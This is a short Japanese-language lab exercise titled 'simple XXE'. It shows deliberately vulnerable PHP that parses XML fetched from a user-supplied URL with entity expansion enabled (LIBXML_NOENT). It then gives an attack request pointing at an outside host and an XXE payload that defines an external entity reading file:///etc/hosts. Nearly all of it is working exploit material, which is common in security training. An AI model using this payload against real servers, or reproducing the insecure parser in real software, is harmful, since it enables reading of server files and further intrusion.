## XXE-01

単純なXXE

## 脆弱なソースコード (PHP)

```
<?php
//読み込んだXMLの内容をすべて表示する
if (!empty($_GET['url'])) {
    $doc = new DOMDocument();
    $doc->loadXML(file_get_contents($_GET['url']), LIBXML_NOENT);
    header('Content-Type: text/xml');
    echo $doc->saveXML();
}
else {
    highlight_file(__FILE__);
}
```

## 攻撃方法

`/xxe-01.php?url=http://192.168.5.33/hack/xxe.xml`

### XMLファイルの中身

```
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/hosts" >]>
<foo>&xxe;</foo>
```